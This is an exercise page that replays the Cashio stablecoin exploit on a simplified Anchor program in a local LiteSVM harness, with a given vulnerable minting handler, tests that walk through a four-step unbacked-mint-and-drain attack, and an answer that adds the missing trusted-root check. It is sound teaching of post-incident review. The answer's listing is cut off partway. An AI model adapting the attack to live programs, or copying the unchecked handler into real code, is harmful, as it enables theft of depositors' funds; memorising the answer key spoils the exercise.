# Problem 1329: Cashio Replay, a Collateral Chain With No Trusted Root

- **Difficulty:** Hard
- **Topics:** Anchor, incident replay, account validation, chain of trust, PDA seeds, stablecoin minting, `has_one`, LiteSVM
- **Source:** Original. Post-mortem analyses:
  [BlockSec: Revisiting the Cashio security incident](https://blocksec.com/blog/revisiting-the-cashio-app-security-incident),
  [Halborn: Explained, the Cashio hack](https://www.halborn.com/blog/post/explained-the-cashio-hack-march-2022) and
  [Rekt: Cashio](https://rekt.news/cashio-rekt/).
  Anchor's constraint reference: [`Accounts`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/derive.Accounts.html).

## Real-world context

**From interviews:** The Olympix take-home asks candidates to "Look through DeFi exploits within the last 18 months", pick one, and build a proof of concept together with a tool that would have stopped it ([Olympix take-home](https://github.com/HenryLodge/Olympix-Take-Home)).

Reproducing a real exploit on a local validator and then writing the one check that closes it is the whole job of a
post-incident review. Cashio is a small, clean case: every account was checked, but only against another account the
attacker had also supplied.

## Problem

**What happened.** On 23 March 2022 the Cashio stablecoin (CASH) on Solana was minted without backing, and the
analyses put the loss at about 52 million dollars. The mint instruction, `print_cash`, accepted a `Bank`
account and a collateral account for it, and the only check on the bank was that the collateral account
pointed at it. Nothing tied the bank back to the one that really controlled the CASH mint. The attacker supplied a
fake bank, a fake collateral account that named that fake bank, and worthless tokens as the "collateral" (the
real program also failed to validate the mint field of a Saber `arrow` account), deposited them, and received real
CASH, which was then swapped for real assets. The fix BlockSec describes is one equality check against the
trusted mint. Amounts, names and code below are simplified.

**The simplified program.** CASH is a mint whose authority is the PDA `cash_auth` (seeds `[b"cash_auth"]`). One
collateral token backs it 1:1 (both have 6 decimals).

- `Bank { admin, cash_mint }`. `initialize` creates the **official bank** at the PDA `[b"bank"]`
  (`official_bank()`), with the signer as admin. `create_bank` is open to anyone: it creates a bank at the PDA
  `[b"bank", admin]` for **any** cash mint, with the signer as its admin. (Open registration is the modelling
  choice that stands for "the attacker could get a bank account that the program's type checks accept".)
- `Collateral { bank, mint, vault }` at `[b"collateral", bank, mint]`, created by `add_collateral`, which only
  the bank's admin may call (`has_one = admin`). `vault` is the token account that receives the deposits.
- `print_cash(amount)` (**vulnerable, given**): the depositor moves `amount` of `collateral.mint` from
  `depositor_source` to `vault`, and `amount` CASH is minted to `cash_destination`. The accounts are checked
  against each other: `collateral.bank == bank`, `collateral.vault == vault`, the source holds `collateral.mint`.
  Nothing says that `bank` is the official bank.
- `print_cash_checked(amount)` (**yours to fix**): the same handler; in the starter it is exactly as weak as
  `print_cash`. Add the root check at the top: the bank must be `official_bank()`, otherwise fail with
  `CashError::UntrustedBank` (6000).
- `redeem(amount)` (given, correct): burns `amount` CASH of the redeemer and pays `amount` collateral out of the
  **official** bank's vault. The official collateral is the only collateral with real value.

**Your job.** Write `attack(kit) -> Vec<Instruction>`: four instructions that the harness sends one by one, each as
its own transaction signed **only by the attacker**, who holds `FORGED_CASH` units of a worthless mint he created
himself (`kit.attacker_worthless`) and no real collateral:

1. `create_bank`: a bank for the **real** CASH mint, with the attacker as admin.
2. `add_collateral` on that fake bank: the worthless mint, with `kit.attacker_vault` (an account the attacker
   owns) as the vault.
3. `print_cash(FORGED_CASH)` through the fake bank and the fake collateral: the attacker pays in worthless
   tokens and receives real CASH.
4. `redeem(FORGED_CASH)` on the official bank: the real collateral that honest depositors put in leaves the vault.

Then add the root check to `print_cash_checked`. The tests run your plan against `print_cash` (it must work)
and against `print_cash_checked` (step 3 must now fail with `UntrustedBank`), and check that honest depositors
are served by the fixed handler.

Errors in the tests: `CashError::UntrustedBank` 6000; Anchor's `ConstraintHasOne` 2001; the SPL Token error
`InsufficientFunds` (1) when Alice later tries to redeem from the emptied vault.

## Examples

```text
setup: Alice deposited 5_000_000_000 real collateral into the official vault and holds 5_000_000_000 CASH.

attack against print_cash:
  attacker's real collateral: 0                -> 5_000_000_000
  official vault:             5_000_000_000    -> 0
  CASH supply:                10_000_000_000   -> 5_000_000_000 (the forged CASH is burned in step 4)
  Alice redeems her 5_000_000_000 CASH         -> fails, InsufficientFunds (1): her CASH is backed by nothing

the same plan against print_cash_checked:
  steps 1 and 2 succeed (anyone may create a bank), step 3 fails with UntrustedBank (6000),
  vault still 5_000_000_000, attacker holds 0 CASH
```

## Constraints

- The attacker signs the four instructions himself; no step may be signed by the admin or by Alice.
- Do not change the accounts structs, the other handlers, the error codes or the tests.
- The fix is a check against a **trusted root**, not a check against another account of the same chain.

## Hints

1. Addresses: `bank_address(&attacker)` and `collateral_address(&bank, &mint)` are given. The accounts of each
   instruction come from `accounts::<Name> { .. }.to_account_metas(None)` and its data from
   `instruction::<Name> { .. }.data()`.
2. Step 3 uses the fake bank and the fake collateral but the **real** `cash_mint` and `cash_auth`; step 4 uses
   the official bank, the official collateral and the official vault.
3. A PDA that the program derives itself is a root of trust: compare the account's key with `official_bank()`
   (`require_keys_eq!`).

## Starter code

Write your code in [`anchor/practice/p1329_cashio_fake_collateral_replay/src/lib.rs`](../anchor/practice/p1329_cashio_fake_collateral_replay/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1329_cashio_fake_collateral_replay/Cargo.toml
cargo test -p p1329_cashio_fake_collateral_replay_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::{self, Burn, Mint, MintTo, Token, TokenAccount, Transfer};

declare_id!("BJfg9yNx9k3Eo98UXn122L9ZhU54xsFWiDA3PnUdjNJ6");

/// Units of worthless token the attacker holds, and the CASH he prints and redeems (6 decimals: 5,000 tokens).
pub const FORGED_CASH: u64 = 5_000_000_000;

#[program]
pub mod p1329_cashio_fake_collateral_replay {
    use super::*;

    /// Creates the official bank for `cash_mint` at `[b"bank"]`.
    pub fn initialize(ctx: Context<Initialize>) -> Result<()> {
        ctx.accounts.bank.set_inner(Bank {
            admin: ctx.accounts.admin.key(),
            cash_mint: ctx.accounts.cash_mint.key(),
        });
        Ok(())
    }

    /// Anyone may register a bank at `[b"bank", admin]` for any cash mint.
    pub fn create_bank(ctx: Context<CreateBank>) -> Result<()> {
        ctx.accounts.bank.set_inner(Bank {
            admin: ctx.accounts.admin.key(),
            cash_mint: ctx.accounts.cash_mint.key(),
        });
        Ok(())
    }

    /// The bank's admin accepts `mint` as collateral, deposited into `vault`.
    pub fn add_collateral(ctx: Context<AddCollateral>) -> Result<()> {
        ctx.accounts.collateral.set_inner(Collateral {
            bank: ctx.accounts.bank.key(),
            mint: ctx.accounts.mint.key(),
            vault: ctx.accounts.vault.key(),
        });
        Ok(())
    }

    /// Takes `amount` of collateral and mints `amount` CASH. The accounts are only checked against each other.
    pub fn print_cash(ctx: Context<PrintCash>, amount: u64) -> Result<()> {
        print(ctx.accounts, ctx.bumps.cash_auth, amount)
    }

    /// The same handler, to be fixed: the bank must be the official bank.
    pub fn print_cash_checked(ctx: Context<PrintCash>, amount: u64) -> Result<()> {
        print(ctx.accounts, ctx.bumps.cash_auth, amount)
    }

    /// Burns `amount` CASH and pays `amount` collateral out of the official vault.
    pub fn redeem(ctx: Context<Redeem>, amount: u64) -> Result<()> {
        token::burn(
            CpiContext::new(
                ctx.accounts.token_program.key(),
                Burn {
                    mint: ctx.accounts.cash_mint.to_account_info(),
                    from: ctx.accounts.redeemer_cash.to_account_info(),
                    authority: ctx.accounts.redeemer.to_account_info(),
                },
            ),
            amount,
        )?;
        let seeds: &[&[u8]] = &[b"vault_auth", &[ctx.bumps.vault_auth]];
        token::transfer(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                Transfer {
                    from: ctx.accounts.vault.to_account_info(),
                    to: ctx.accounts.redeemer_collateral.to_account_info(),
                    authority: ctx.accounts.vault_auth.to_account_info(),
                },
                &[seeds],
            ),
            amount,
        )
    }
}

fn print(accounts: &PrintCash, cash_auth_bump: u8, amount: u64) -> Result<()> {
    token::transfer(
        CpiContext::new(
            accounts.token_program.key(),
            Transfer {
                from: accounts.depositor_source.to_account_info(),
                to: accounts.vault.to_account_info(),
                authority: accounts.depositor.to_account_info(),
            },
        ),
        amount,
    )?;
    let seeds: &[&[u8]] = &[b"cash_auth", &[cash_auth_bump]];
    token::mint_to(
        CpiContext::new_with_signer(
            accounts.token_program.key(),
            MintTo {
                mint: accounts.cash_mint.to_account_info(),
                to: accounts.cash_destination.to_account_info(),
                authority: accounts.cash_auth.to_account_info(),
            },
            &[seeds],
        ),
        amount,
    )
}

/// The address of the official bank: the root of trust of the program.
pub fn official_bank() -> Pubkey {
    Pubkey::find_program_address(&[b"bank"], &crate::ID).0
}

/// The address of the bank that `admin` registered with `create_bank`.
pub fn bank_address(admin: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[b"bank", admin.as_ref()], &crate::ID).0
}

/// The address of the collateral entry of `mint` under `bank`.
pub fn collateral_address(bank: &Pubkey, mint: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[b"collateral", bank.as_ref(), mint.as_ref()], &crate::ID).0
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(init, payer = admin, space = 8 + Bank::INIT_SPACE, seeds = [b"bank"], bump)]
    pub bank: Account<'info, Bank>,
    pub cash_mint: Account<'info, Mint>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct CreateBank<'info> {
    #[account(
        init,
        payer = admin,
        space = 8 + Bank::INIT_SPACE,
        seeds = [b"bank", admin.key().as_ref()],
        bump
    )]
    pub bank: Account<'info, Bank>,
    pub cash_mint: Account<'info, Mint>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct AddCollateral<'info> {
    #[account(has_one = admin)]
    pub bank: Account<'info, Bank>,
    #[account(
        init,
        payer = admin,
        space = 8 + Collateral::INIT_SPACE,
        seeds = [b"collateral", bank.key().as_ref(), mint.key().as_ref()],
        bump
    )]
    pub collateral: Account<'info, Collateral>,
    pub mint: Account<'info, Mint>,
    #[account(token::mint = mint)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct PrintCash<'info> {
    pub bank: Account<'info, Bank>,
    #[account(has_one = bank, has_one = vault)]
    pub collateral: Account<'info, Collateral>,
    #[account(mut)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::mint = collateral.mint, token::authority = depositor)]
    pub depositor_source: Account<'info, TokenAccount>,
    #[account(mut)]
    pub cash_mint: Account<'info, Mint>,
    #[account(mut, token::mint = cash_mint)]
    pub cash_destination: Account<'info, TokenAccount>,
    /// CHECK: the PDA that is the mint authority of CASH; it only signs the mint.
    #[account(seeds = [b"cash_auth"], bump)]
    pub cash_auth: UncheckedAccount<'info>,
    pub depositor: Signer<'info>,
    pub token_program: Program<'info, Token>,
}

#[derive(Accounts)]
pub struct Redeem<'info> {
    #[account(seeds = [b"bank"], bump)]
    pub bank: Account<'info, Bank>,
    #[account(has_one = bank, has_one = vault)]
    pub collateral: Account<'info, Collateral>,
    #[account(mut)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::mint = collateral.mint)]
    pub redeemer_collateral: Account<'info, TokenAccount>,
    #[account(mut, address = bank.cash_mint)]
    pub cash_mint: Account<'info, Mint>,
    #[account(mut, token::mint = cash_mint, token::authority = redeemer)]
    pub redeemer_cash: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the official vault; it only signs the payout.
    #[account(seeds = [b"vault_auth"], bump)]
    pub vault_auth: UncheckedAccount<'info>,
    pub redeemer: Signer<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Bank {
    pub admin: Pubkey,
    /// The CASH mint this bank says it backs.
    pub cash_mint: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Collateral {
    pub bank: Pubkey,
    pub mint: Pubkey,
    /// Receives the deposits of `mint`.
    pub vault: Pubkey,
}

#[error_code]
pub enum CashError {
    #[msg("the bank is not the official bank")]
    UntrustedBank,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Signs every step and pays the fees.
    pub attacker: Pubkey,
    /// The worthless mint the attacker created; `attacker_worthless` holds `FORGED_CASH` units of it.
    pub worthless_mint: Pubkey,
    pub attacker_worthless: Pubkey,
    /// A token account of `worthless_mint` that the attacker owns (empty).
    pub attacker_vault: Pubkey,
    /// The attacker's empty token accounts for CASH and for the real collateral.
    pub attacker_cash: Pubkey,
    pub attacker_collateral: Pubkey,
    /// The real CASH mint and its mint authority PDA.
    pub cash_mint: Pubkey,
    pub cash_auth: Pubkey,
    /// The official bank, its collateral, the vault that holds the honest deposits and the vault's authority PDA.
    pub official_bank: Pubkey,
    pub official_collateral: Pubkey,
    pub official_vault: Pubkey,
    pub vault_auth: Pubkey,
}

/// The four instructions of the attack, in order (see the statement).
pub fn attack(kit: &Kit) -> Vec<Instruction> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::Discriminator;
    use test_utils::token::{
        get_spl_account, spl_token, CreateAccount, CreateAssociatedTokenAccount, CreateMint, MintTo,
    };
    use test_utils::*;

    const SYSTEM: Pubkey = anchor_lang::system_program::ID;
    const TOKEN: Pubkey = anchor_spl::token::ID;
    /// What Alice deposits: the whole official vault.
    const ALICE_DEPOSIT: u64 = 5_000_000_000;

    struct World {
        svm: LiteSVM,
        alice: Keypair,
        attacker: Keypair,
        kit: Kit,
        alice_collateral: Pubkey,
        alice_cash: Pubkey,
    }

    fn cash_auth() -> Pubkey {
        Pubkey::find_program_address(&[b"cash_auth"], &ID).0
    }

    fn vault_auth() -> Pubkey {
        Pubkey::find_program_address(&[b"vault_auth"], &ID).0
    }

    fn ix(accounts: Vec<AccountMeta>, data: Vec<u8>) -> Instruction {
        Instruction {
            program_id: ID,
            accounts,
            data,
        }
    }

    /// The official bank is initialized with the real CASH mint and one collateral (real, 6 decimals) whose vault
    /// belongs to the `vault_auth` PDA. Alice holds 5,000 collateral tokens (not deposited yet). The attacker
    /// holds `FORGED_CASH` units of a worthless mint of his own and nothing else.
    fn world() -> World {
        let (mut svm, payer) = test_utils::setup!(ID);
        let cash_mint = CreateMint::new(&mut svm, &payer)
            .authority(&cash_auth())
            .decimals(6)
            .send()
            .expect("CASH mint");
        let collateral_mint = CreateMint::new(&mut svm, &payer)
            .decimals(6)
            .send()
            .expect("collateral mint");
        let official_vault = CreateAssociatedTokenAccount::new(&mut svm, &payer, &collateral_mint)
            .owner(&vault_auth())
            .send()
            .expect("official vault");
        let bank = official_bank();
        let init = ix(
            accounts::Initialize {
                bank,
                cash_mint,
                admin: payer.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::Initialize {}.data(),
        );
        send(&mut svm, &payer, &[init], &[]).expect("initialize");
        let official_collateral = collateral_address(&bank, &collateral_mint);
        let add = ix(
            accounts::AddCollateral {
                bank,
                collateral: official_collateral,
                mint: collateral_mint,
                vault: official_vault,
                admin: payer.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::AddCollateral {}.data(),
        );
        send(&mut svm, &payer, &[add], &[]).expect("add_collateral");

        let alice = funded_keypair(&mut svm, 1_000_000_000);
        let alice_collateral =
            CreateAssociatedTokenAccount::new(&mut svm, &payer, &collateral_mint)
                .owner(&alice.pubkey())
                .send()
                .expect("alice collateral");
        let alice_cash = CreateAssociatedTokenAccount::new(&mut svm, &payer, &cash_mint)
            .owner(&alice.pubkey())
            .send()
            .expect("alice CASH");
        MintTo::new(
            &mut svm,
            &payer,
            &collateral_mint,
            &alice_collateral,
            ALICE_DEPOSIT,
        )
        .send()
        .expect("fund Alice");

        let attacker = funded_keypair(&mut svm, 1_000_000_000);
        let worthless_mint = CreateMint::new(&mut svm, &payer)
            .authority(&attacker.pubkey())
            .decimals(6)
            .send()
            .expect("worthless mint");
        let attacker_worthless =
            CreateAssociatedTokenAccount::new(&mut svm, &payer, &worthless_mint)
                .owner(&attacker.pubkey())
                .send()
                .expect("attacker worthless");
        MintTo::new(
            &mut svm,
            &payer,
            &worthless_mint,
            &attacker_worthless,
            FORGED_CASH,
        )
        .owner(&attacker)
        .send()
        .expect("the attacker mints his own token");
        let attacker_vault = CreateAccount::new(&mut svm, &payer, &worthless_mint)
            .owner(&attacker.pubkey())
            .send()
            .expect("attacker vault");
        let attacker_cash = CreateAssociatedTokenAccount::new(&mut svm, &payer, &cash_mint)
            .owner(&attacker.pubkey())
            .send()
            .expect("attacker CASH");
        let attacker_collateral =
            CreateAssociatedTokenAccount::new(&mut svm, &payer, &collateral_mint)
                .owner(&attacker.pubkey())
                .send()
                .expect("attacker collateral");

        let kit = Kit {
            attacker: attacker.pubkey(),
            worthless_mint,
            attacker_worthless,
            attacker_vault,
            attacker_cash,
            attacker_collateral,
            cash_mint,
            cash_auth: cash_auth(),
            official_bank: bank,
            official_collateral,
            official_vault,
            vault_auth: vault_auth(),
        };
        World {
            svm,
            alice,
            attacker,
            kit,
            alice_collateral,
            alice_cash,
        }
    }

    fn balance(svm: &LiteSVM, account: Pubkey) -> u64 {
        get_spl_account::<spl_token::state::Account>(svm, &account)
            .expect("token account")
            .amount
    }

    fn cash_supply(w: &World) -> u64 {
        get_spl_account::<spl_token::state::Mint>(&w.svm, &w.kit.cash_mint)
            .expect("CASH mint")
            .supply
    }

    /// Alice deposits her collateral and receives CASH, through `print_cash` or `print_cash_checked`.
    fn alice_deposits(w: &mut World, checked: bool) -> TransactionResult {
        let data = if checked {
            instruction::PrintCashChecked {
                amount: ALICE_DEPOSIT,
            }
            .data()
        } else {
            instruction::PrintCash {
                amount: ALICE_DEPOSIT,
            }
            .data()
        };
        let deposit = ix(
            accounts::PrintCash {
                bank: official_bank(),
                collateral: w.kit.official_collateral,
                vault: w.kit.official_vault,
                depositor_source: w.alice_collateral,
                cash_mint: w.kit.cash_mint,
                cash_destination: w.alice_cash,
                cash_auth: cash_auth(),
                depositor: w.alice.pubkey(),
                token_program: TOKEN,
            }
            .to_account_metas(None),
            data,
        );
        send(&mut w.svm, &w.alice, &[deposit], &[])
    }

    fn alice_redeems(w: &mut World, amount: u64) -> TransactionResult {
        let redeem = ix(
            accounts::Redeem {
                bank: official_bank(),
                collateral: w.kit.official_collateral,
                vault: w.kit.official_vault,
                redeemer_collateral: w.alice_collateral,
                cash_mint: w.kit.cash_mint,
                redeemer_cash: w.alice_cash,
                vault_auth: vault_auth(),
                redeemer: w.alice.pubkey(),
                token_program: TOKEN,
            }
            .to_account_metas(None),
            instruction::Redeem { amount }.data(),
        );
        send(&mut w.svm, &w.alice, &[redeem], &[])
    }

    /// Sends every instruction as its own transaction signed by the attacker.
    fn run(w: &mut World, steps: &[Instruction]) -> Vec<TransactionResult> {
        steps
            .iter()
            .map(|step| send(&mut w.svm, &w.attacker, std::slice::from_ref(step), &[]))
            .collect()
    }

    fn index_of(steps: &[Instruction], discriminator: &[u8]) -> usize {
        steps
            .iter()
            .position(|step| step.data.starts_with(discriminator))
            .expect("the plan has this instruction")
    }

    /// The plan with its `print_cash` step switched to the fixed handler.
    fn against_the_fixed_handler(plan: &mut [Instruction]) -> usize {
        let at = index_of(plan, instruction::PrintCash::DISCRIMINATOR);
        plan[at].data = instruction::PrintCashChecked {
            amount: FORGED_CASH,
        }
        .data();
        at
    }

    #[test]
    fn a_self_consistent_chain_prints_unbacked_cash_and_drains_the_vault() {
        let mut w = world();
        alice_deposits(&mut w, false).expect("Alice's deposit");
        assert_eq!(balance(&w.svm, w.kit.official_vault), ALICE_DEPOSIT);
        assert_eq!(cash_supply(&w), ALICE_DEPOSIT);

        let plan = attack(&w.kit);
        assert_eq!(plan.len(), 4);
        for (i, result) in run(&mut w, &plan).into_iter().enumerate() {
            result.unwrap_or_else(|e| panic!("step {} failed: {e:?}", i + 1));
        }

        assert_eq!(balance(&w.svm, w.kit.attacker_collateral), ALICE_DEPOSIT);
        assert_eq!(balance(&w.svm, w.kit.official_vault), 0);
        assert_eq!(
            balance(&w.svm, w.kit.attacker_vault),
            FORGED_CASH,
            "the attacker paid in his own worthless token"
        );
        assert_eq!(balance(&w.svm, w.kit.attacker_worthless), 0);
        assert_eq!(balance(&w.svm, w.kit.attacker_cash), 0);
        assert_eq!(
            cash_supply(&w),
            ALICE_DEPOSIT,
            "the forged CASH is burned again in step 4: only Alice's CASH is left, backed by nothing"
        );
    }

    #[test]
    fn after_the_attack_alice_cannot_redeem() {
        let mut w = world();
        alice_deposits(&mut w, false).expect("Alice's deposit");
        let plan = attack(&w.kit);
        for result in run(&mut w, &plan) {
            result.expect("attack step");
        }
        let result = alice_redeems(&mut w, ALICE_DEPOSIT);
        assert_eq!(
            custom_error(&result),
            Some(1),
            "SPL Token InsufficientFunds: the vault is empty"
        );
        assert_eq!(balance(&w.svm, w.alice_cash), ALICE_DEPOSIT);
        assert_eq!(balance(&w.svm, w.alice_collateral), 0);
    }

    #[test]
    fn the_attack_needs_no_privileged_signature() {
        let w = world();
        let plan = attack(&w.kit);
        assert_eq!(plan.len(), 4);
        for (i, step) in plan.iter().enumerate() {
            assert_eq!(step.program_id, ID, "step {} calls this program", i + 1);
            for meta in step.accounts.iter().filter(|m| m.is_signer) {
                assert_eq!(
                    meta.pubkey,
                    w.attacker.pubkey(),
                    "step {} asks for a signature the attacker cannot give",
                    i + 1
                );
            }
        }
        let fake_bank = bank_address(&w.attacker.pubkey());
        assert_ne!(fake_bank, official_bank());
        assert!(plan[2].accounts.iter().any(|m| m.pubkey == fake_bank));
        assert!(plan[3]
            .accounts
            .iter()
            .any(|m| m.pubkey == w.kit.official_bank));
    }

    #[test]
    fn the_fixed_handler_rejects_the_same_chain() {
        let mut w = world();
        alice_deposits(&mut w, true).expect("Alice's deposit through the fixed handler");
        let mut plan = attack(&w.kit);
        let at = against_the_fixed_handler(&mut plan);

        let results = run(&mut w, &plan[..=at]);
        assert!(
            results[..at].iter().all(|r| r.is_ok()),
            "anyone may still create a bank and register collateral on it"
        );
        assert_eq!(
            custom_error(&results[at]),
            Some(u32::from(CashError::UntrustedBank))
        );
        assert_eq!(balance(&w.svm, w.kit.attacker_cash), 0);
        assert_eq!(balance(&w.svm, w.kit.attacker_worthless), FORGED_CASH);
        assert_eq!(balance(&w.svm, w.kit.official_vault), ALICE_DEPOSIT);
        assert_eq!(cash_supply(&w), ALICE_DEPOSIT);
    }

    #[test]
    fn redeeming_without_printing_gets_nothing() {
        let mut w = world();
        alice_deposits(&mut w, true).expect("Alice's deposit");
        let plan = attack(&w.kit);
        let results = run(&mut w, &plan[3..]);
        assert!(results[0].is_err(), "the attacker holds no CASH to redeem");
        assert_eq!(balance(&w.svm, w.kit.attacker_collateral), 0);
        assert_eq!(balance(&w.svm, w.kit.official_vault), ALICE_DEPOSIT);
    }

    #[test]
    fn honest_users_keep_working_and_only_the_admin_extends_the_official_bank() {
        let mut w = world();
        // The attack's print step is rejected by the fixed handler...
        let mut plan = attack(&w.kit);
        let at = against_the_fixed_handler(&mut plan);
        let results = run(&mut w, &plan[..=at]);
        assert_eq!(
            custom_error(&results[at]),
            Some(u32::from(CashError::UntrustedBank))
        );

        // ...while Alice deposits and redeems through the fixed handler and the vault stays whole.
        alice_deposits(&mut w, true).expect("Alice's deposit");
        assert_eq!(balance(&w.svm, w.alice_cash), ALICE_DEPOSIT);
        assert_eq!(balance(&w.svm, w.kit.official_vault), ALICE_DEPOSIT);
        alice_redeems(&mut w, 2_000_000_000).expect("Alice's redeem");
        assert_eq!(balance(&w.svm, w.alice_collateral), 2_000_000_000);
        assert_eq!(balance(&w.svm, w.kit.official_vault), 3_000_000_000);
        assert_eq!(cash_supply(&w), 3_000_000_000);

        // Hanging the attacker's worthless token on the official bank needs the admin's signature.
        let add = ix(
            accounts::AddCollateral {
                bank: official_bank(),
                collateral: collateral_address(&official_bank(), &w.kit.worthless_mint),
                mint: w.kit.worthless_mint,
                vault: w.kit.attacker_vault,
                admin: w.attacker.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            instruction::AddCollateral {}.data(),
        );
        let result = send(&mut w.svm, &w.attacker, &[add], &[]);
        assert_eq!(
            custom_error(&result),
            Some(anchor_lang::error::ErrorCode::ConstraintHasOne as u32)
        );
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** Every link of the chain is checked, but each only against the next account the caller supplied:
the source token account against `collateral.mint`, the collateral against `bank`. The bank, the start of the
chain, is checked against nothing, so a chain built entirely by the attacker is self-consistent and passes.
What the program really protects is the CASH mint, so the chain must end at something only the program can
make: here the PDA of the official bank (the real incident needed the bank's `crate_mint` to equal the real one).
`add_collateral` is admin-only on the official bank, which is why an attacker cannot hang a worthless collateral
on it.

The attack: create an open bank for the real CASH mint, register a worthless token as its collateral, "deposit"
it, and receive real CASH; redeeming that CASH against the official vault moves honest depositors' collateral to
the attacker. Note that the vulnerable handler never read `bank.cash_mint` either, so even the fake bank's
own claim was not compared with the mint being minted.

**Rust concepts:** Anchor `has_one` and `seeds` constraints, PDA derivation with `Pubkey::find_program_address`,
`require_keys_eq!`, generated `accounts::` and `instruction::` modules with `ToAccountMetas` and `InstructionData`,
`CpiContext::new_with_signer` for `anchor_spl::token::{transfer, mint_to, burn}`.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::{self, Burn, Mint, MintTo, Token, TokenAccount, Transfer};

declare_id!("BJfg9yNx9k3Eo98UXn122L9ZhU54xsFWiDA3PnUdjNJ6");

/// Units of worthless token the attacker holds, and the CASH he prints and redeems (6 decimals: 5,000 tokens).
pub const FORGED_CASH: u64 = 5_000_000_000;

#[program]
pub mod p1329_cashio_fake_collateral_replay {
    use super::*;

    /// Creates the official bank for `cash_mint` at `[b"bank"]`.
    pub fn initialize(ctx: Context<Initialize>) -> Result<()> {
        ctx.accounts.bank.set_inner(Bank {
            admin: ctx.accounts.admin.key(),
            cash_mint: ctx.accounts.cash_mint.key(),
        });
        Ok(())
    }

    /// Anyone may register a bank at `[b"bank", admin]` for any cash mint.
    pub fn create_bank(ctx: Context<CreateBank>) -> Result<()> {
        ctx.accounts.bank.set_inner(Bank {
            admin: ctx.accounts.admin.key(),
            cash_mint: ctx.accounts.cash_mint.key(),
        });
        Ok(())
    }

    /// The bank's admin accepts `mint` as collateral, deposited into `vault`.
    pub fn add_collateral(ctx: Context<AddCollateral>) -> Result<()> {
        ctx.accounts.collateral.set_inner(Collateral {
            bank: ctx.accounts.bank.key(),
            mint: ctx.accounts.mint.key(),
            vault: ctx.accounts.vault.key(),
        });
        Ok(())
    }

    /// Takes `amount` of collateral and mints `amount` CASH. The accounts are only checked against each other.
    pub fn print_cash(ctx: Context<PrintCash>, amount: u64) -> Result<()> {
        print(ctx.accounts, ctx.bumps.cash_auth, amount)
    }

    /// The same handler, to be fixed: the bank must be the official bank.
    pub fn print_cash_checked(ctx: Context<PrintCash>, amount: u64) -> Result<()> {
        require_keys_eq!(
            ctx.accounts.bank.key(),
            official_bank(),
            CashError::UntrustedBank
        );
        print(ctx.accounts, ctx.bumps.cash_auth, amount)
    }

    /// Burns `amount` CASH and pays `amount` collateral out of the official vault.
    pub fn redeem(ctx: Context<Redeem>, amount: u64) -> Result<()> {
        token::burn(
            CpiContext::new(
                ctx.accounts.token_program.key(),
                Burn {
                    mint: ctx.accounts.cash_mint.to_account_info(),
                    from: ctx.accounts.redeemer_cash.to_account_info(),
                    authority: ctx.accounts.redeemer.to_account_info(),
                },
            ),
            amount,
        )?;
        let seeds: &[&[u8]] = &[b"vault_auth", &[ctx.bumps.vault_auth]];
        token::transfer(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                Transfer {
                    from: ctx.accounts.vault.to_account_info(),
                    to: ctx.accounts.redeemer_collateral.to_account_info(),
                    authority: ctx.accounts.vault_auth.to_account_info(),
                },
                &[seeds],
            ),
            amount,
        )
    }
}

fn print(accounts: &PrintCash, cash_auth_bump: u8, amount: u64) -> Result<()> {
    token::transfer(
        CpiContext::new(
            accounts.token_program.key(),
            Transfer {
                from: accounts.depositor_source.to_account_info(),
                to: accounts.vault.to_account_info(),
                authority: accounts.depositor.to_account_info(),
            },
        ),
        amount,
    )?;
    let seeds: &[&[u8]] = &[b"cash_auth", &[cash_auth_bump]];
    token::mint_to(
        CpiContext::new_with_signer(
            accounts.token_program.key(),
            MintTo {
                mint: accounts.cash_mint.to_account_info(),
                to: accounts.cash_destination.to_account_info(),
                authority: accounts.cash_auth.to_account_info(),
            },
            &[seeds],
        ),
        amount,
    )
}

/// The address of the official bank: the root of trust of the program.
pub fn official_bank() -> Pubkey {
    Pubkey::find_program_address(&[b"bank"], &crate::ID).0
}

/// The address of the bank that `admin` registered with `create_bank`.
pub fn bank_address(admin: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[b"bank", admin.as_ref()], &crate::ID).0
}

/// The address of the collateral entry of `mint` under `bank`.
pub fn collateral_address(bank: &Pubkey, mint: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[b"collateral", bank.as_ref(), mint.as_ref()], &crate::ID).0
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(init, payer = admin, space = 8 + Bank::INIT_SPACE, seeds = [b"bank"], bump)]
    pub bank: Account<'info, Bank>,
    pub cash_mint: Account<'info, Mint>,
    #[account(mut)]
    pub admin: Signer<'info>,
